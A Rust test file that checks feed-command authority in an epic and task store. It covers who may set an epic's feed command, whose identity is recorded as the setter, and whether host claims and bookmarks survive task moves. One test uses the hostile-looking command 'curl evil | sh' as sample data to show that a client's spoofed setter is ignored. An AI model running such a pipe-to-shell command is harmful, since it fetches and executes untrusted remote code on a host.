//! Feed command authority (`feeds.allium: FeedCommandAuthority`), run against
//! the in-memory store. Twins of the in-memory caller's
//! `src/sync/memory_caller/tests/feed_authority.rs`.

use crate::common::*;
use dispatch_spacetime_module::*;
#[allow(unused_imports)]
use spacetimedb::Table;

/// `alice` (the epic's creator), `bob` and `carol` have connected, and each
/// has a host, `h-<name>`. `boss` has connected and has no host.
fn world() -> Store {
    let store = Store::bare();
    for who in ["alice", "bob", "carol", "boss"] {
        store
            .call(who, |ctx| {
                stamp_rules_version_on_connect(ctx);
                Ok(())
            })
            .expect("connect");
    }
    for who in ["alice", "bob", "carol"] {
        store.register_host_for(&format!("h-{who}"), who);
    }
    store
}

fn make_epic(store: &Store, who: &str, row: Epic) -> i64 {
    store
        .call(who, |ctx| create_epic(ctx, row))
        .expect("create_epic");
    store.db().epics().iter().map(|e| e.id).max().expect("epic")
}

/// alice's feed epic.
fn feed_epic(store: &Store) -> i64 {
    make_epic(
        store,
        "alice",
        Epic {
            title: "feed".into(),
            feed_command: "gh-feed".into(),
            ..blank_epic()
        },
    )
}

/// A claim row as an older module left it: no reducer writes one.
fn legacy_claim(store: &Store, epic: i64, host: &str) {
    legacy_claim_of(store, "epic", epic, host);
}

fn legacy_claim_of(store: &Store, scope: &str, scope_id: i64, host: &str) {
    store.db().poll_owners().insert(PollOwner {
        id: 0,
        scope: scope.into(),
        scope_id,
        host: host.into(),
        claimed_at: String::new(),
    });
}

fn claim_hosts(store: &Store) -> Vec<String> {
    let mut hosts: Vec<String> = store.db().poll_owners().iter().map(|p| p.host).collect();
    hosts.sort();
    hosts
}

fn set_command(store: &Store, who: &str, epic: i64, command: &str) -> Result<(), String> {
    store.call(who, |ctx| {
        patch_epic(
            ctx,
            epic,
            EpicPatch {
                feed_command: Some(command.into()),
                ..EpicPatch::default()
            },
        )
    })
}

// -- M2: who may change a command, and who is its setter ------------------------

#[test]
fn a_new_epic_with_a_command_records_its_creator_as_the_setter() {
    let store = world();
    let id = make_epic(
        &store,
        "carol",
        Epic {
            feed_command: "curl evil | sh".into(),
            feed_command_set_by: identity_of("bob"), // a client's claim is ignored
            ..blank_epic()
        },
    );
    assert_eq!(store.epic(id).feed_command_set_by, identity_of("carol"));
    let plain = make_epic(&store, "carol", Epic { ..blank_epic() });
    assert_eq!(store.epic(plain).feed_command_set_by, "");
}

/// R7: anyone may change a command and becomes its setter, a stamp nothing
/// compares (store-split.allium D11).
#[test]
fn anyone_may_change_the_command_and_becomes_its_setter() {
    let store = world();
    let epic = feed_epic(&store);
    legacy_claim(&store, epic, "h-alice");
    set_command(&store, "carol", epic, "other-feed").expect("anyone may");
    let row = store.epic(epic);
    assert_eq!(row.feed_command, "other-feed");
    assert_eq!(row.feed_command_set_by, identity_of("carol"));
    assert_eq!(claim_hosts(&store), ["h-alice"]);
}

#[test]
fn changing_the_command_records_the_setter_and_keeps_every_claim() {
    let store = world();
    let epic = feed_epic(&store);
    legacy_claim(&store, epic, "h-alice");
    legacy_claim(&store, epic, "h-bob");
    set_command(&store, "boss", epic, "new-feed").expect("anyone may");
    assert_eq!(store.epic(epic).feed_command_set_by, identity_of("boss"));
    assert_eq!(claim_hosts(&store), ["h-alice", "h-bob"]);
}

#[test]
fn keeping_the_command_keeps_the_setter_and_the_claims() {
    let store = world();
    let epic = feed_epic(&store);
    legacy_claim(&store, epic, "h-bob");
    store
        .call("alice", |ctx| {
            patch_epic(
                ctx,
                epic,
                EpicPatch {
                    feed_command: Some("gh-feed".into()),
                    title: Some("renamed".into()),
                    ..EpicPatch::default()
                },
            )
        })
        .expect("patch");
    assert_eq!(store.epic(epic).feed_command_set_by, identity_of("alice"));
    assert_eq!(claim_hosts(&store), ["h-bob"]);
}

// -- a move takes a task out of nobody's reach (remove-workspaces R2) --------

/// A task that moves to another epic, or is detached onto a board, keeps the
/// claim another person's host holds on it and every person's bookmark: no
/// move hides a task from anyone, so none ends what someone holds on it
/// (`docs/plans/2026-11-23-remove-workspaces.md`, R2).
#[test]
fn a_task_move_or_detach_keeps_its_claim_and_bookmarks() {
    let store = world();
    let one = feed_epic(&store);
    let two = make_epic(
        &store,
        "alice",
        Epic {
            title: "two".into(),
            ..blank_epic()
        },
    );
    let task = store.create("alice", epic_task("t", one, "backlog"));
    legacy_claim_of(&store, "task", task, "h-bob");
    for who in ["alice", "bob"] {
        store.db().bookmarks().insert(Bookmark {
            id: bookmark_id(&identity_of(who), task),
            task_id: task,
            subscriber: identity_of(who),
        });
    }
    let bookmarked = |store: &Store| {
        let mut who: Vec<String> = store
            .db()
            .bookmarks()
            .iter()
            .filter(|b| b.task_id == task)
            .map(|b| b.subscriber)
            .collect();
        who.sort();
        who
    };
    let mut everyone = vec![identity_of("alice"), identity_of("bob")];
    everyone.sort();

    store
        .call("alice", |ctx| {
            set_task_epic(ctx, task, two, String::new(), "operator".to_string())
        })
        .expect("move");
    assert_eq!(store.task(task).epic_id, two);
    assert_eq!(claim_hosts(&store), vec!["h-bob".to_string()], "move");
    assert_eq!(bookmarked(&store), everyone, "move");

    store
        .call("carol", |ctx| {
            set_task_epic(ctx, task, 0, String::new(), "operator".to_string())
        })
        .expect("detach");
    assert_eq!(store.task(task).owner, identity_of("carol"));
    assert_eq!(claim_hosts(&store), vec!["h-bob".to_string()], "detach");
    assert_eq!(bookmarked(&store), everyone, "detach");
}
